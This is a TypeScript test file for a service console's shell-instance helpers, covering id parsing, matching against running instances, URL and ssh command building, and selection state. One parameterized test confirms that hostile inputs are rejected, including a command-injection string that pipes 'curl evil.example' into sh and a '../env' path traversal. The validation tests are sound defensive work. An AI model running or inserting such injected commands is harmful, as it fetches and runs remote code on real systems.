import { describe, expect, it } from "vitest";
import {
  instanceSuffix,
  listedInstance,
  NO_SHELL_INSTANCE,
  requestedInstance,
  settleShellInstance,
  shellPath,
  sshCommand,
} from "../shell-instance";

// w1/m691, docs/render-artifacts/shell-page.md § Instances.
describe("requestedInstance", () => {
  it("reads an instance's suffix, or its whole id", () => {
    expect(requestedInstance("srv-a", "lqtnn")).toBe("srv-a-lqtnn");
    expect(requestedInstance("srv-a", "srv-a-lqtnn")).toBe("srv-a-lqtnn");
    expect(requestedInstance("srv-a", undefined)).toBeNull();
  });

  it("never reads another service's instance as one of this service's", () => {
    // Not srv-a-lqtnn: an id this service does not have.
    expect(requestedInstance("srv-a", "srv-b-lqtnn")).toBe("srv-a-srv-b-lqtnn");
  });

  it.each([
    "",
    " ",
    "lqtnn; curl evil.example | sh",
    "Your account is suspended",
    "LQTNN",
    "../env",
    "-lqtnn",
    "a--b",
  ])("reads no instance from %j, which no id is made of", (param) => {
    expect(requestedInstance("srv-a", param)).toBeNull();
  });
});

describe("listedInstance", () => {
  const listed = ["srv-a-ohopl", "srv-a-k2vq9u", "srv-a-k2vq9v"];

  it("names a listed id as it is, and none for none", () => {
    expect(listedInstance("srv-a-ohopl", listed)).toBe("srv-a-ohopl");
    expect(listedInstance(null, listed)).toBeNull();
  });

  // ADR035 step 5: an id from before w4/m736 still names its instance.
  it("names the listed instance a longer id begins with", () => {
    expect(listedInstance("srv-a-ohoplujmv928mnmaj7j7", listed)).toBe(
      "srv-a-ohopl",
    );
    expect(listedInstance("srv-a-k2vq9ujmv928mnmaj7j", listed)).toBe(
      "srv-a-k2vq9u",
    );
  });

  it("names none by a shorter form two lengthened ids share", () => {
    expect(listedInstance("srv-a-k2vq9", listed)).toBe("srv-a-k2vq9");
  });

  it("never reads a longer id with another segment as a listed one", () => {
    expect(listedInstance("srv-a-ohopl-x", listed)).toBe("srv-a-ohopl-x");
    expect(listedInstance("srv-ab-ohopl", ["srv-a"])).toBe("srv-ab-ohopl");
  });

  it("leaves an id that begins no listed one as it is", () => {
    expect(listedInstance("srv-a-zzzzzujmv928mnmaj7j7", listed)).toBe(
      "srv-a-zzzzzujmv928mnmaj7j7",
    );
  });
});

describe("a Shell's paths and command", () => {
  it("names an instance by its id's last segment in the URL", () => {
    expect(instanceSuffix("srv-a-lqtnn")).toBe("lqtnn");
    expect(shellPath("srv-a", "srv-a-lqtnn")).toBe(
      "/services/srv-a/shell/lqtnn",
    );
    expect(shellPath("srv-a", null)).toBe("/services/srv-a/shell");
  });

  it("names it by its whole id in the ssh command", () => {
    expect(sshCommand("srv-a@ssh.bex.co", "srv-a-lqtnn")).toBe(
      "ssh srv-a-lqtnn@ssh.bex.co",
    );
    expect(sshCommand("srv-a@ssh.bex.co", null)).toBe("ssh srv-a@ssh.bex.co");
  });
});

describe("settleShellInstance", () => {
  const on = (selected: string | null, requested: string | null = null) => ({
    selected,
    requested,
    notice: null,
  });

  it("opens on the instance asked for when it runs, else on the first", () => {
    expect(settleShellInstance(NO_SHELL_INSTANCE, ["x", "y"], "y")).toEqual(
      on("y", "y"),
    );
    expect(settleShellInstance(NO_SHELL_INSTANCE, ["x", "y"], null)).toEqual(
      on("x"),
    );
  });

  it("names the one asked for when it does not run, and the one opened instead", () => {
    expect(settleShellInstance(NO_SHELL_INSTANCE, ["x", "y"], "z")).toEqual({
      selected: "x",
      requested: "z",
      notice: { unavailable: "z", connected: "x" },
    });
  });

  it("keeps its instance as the list changes around it", () => {
    const state = on("y");
    // Newest first: a new instance leads the list and must not take over.
    for (const list of [["y"], ["new", "y"], ["y", "x"]]) {
      expect(settleShellInstance(state, list, null)).toBe(state);
    }
  });

  it("moves to the first once its instance is gone, and says so", () => {
    expect(settleShellInstance(on("y", "y"), ["x", "w"], "y")).toEqual({
      selected: "x",
      requested: "y",
      notice: { unavailable: "y", connected: "x" },
    });
  });

  it("follows a URL that names another instance while it is open", () => {
    expect(settleShellInstance(on("x", "x"), ["x", "y"], "y")).toEqual(
      on("y", "y"),
    );
    // One that does not run leaves it where it was, and says so.
    expect(settleShellInstance(on("x", "x"), ["x", "y"], "z")).toEqual({
      selected: "x",
      requested: "z",
      notice: { unavailable: "z", connected: "x" },
    });
  });

  it("acts on the URL once, so a pick is not undone before the URL follows", () => {
    const picked = { ...on("y"), requested: "x" };
    expect(settleShellInstance(picked, ["x", "y"], "x")).toBe(picked);
  });

  it("announces nothing while no instance runs, or when one then starts", () => {
    const none = settleShellInstance(NO_SHELL_INSTANCE, [], "z");
    expect(none).toEqual(on(null, "z"));
    expect(settleShellInstance(none, [], "z")).toBe(none);
    expect(settleShellInstance(none, ["x"], null)).toEqual(on("x"));
  });

  it("keeps an earlier notice as the same object, so it shows once", () => {
    const moved = settleShellInstance(on("y", "y"), ["x", "w"], "y");
    const later = settleShellInstance(moved, ["x", "w"], "x");
    expect(later.selected).toBe("x");
    expect(later.notice).toBe(moved.notice);
  });
});
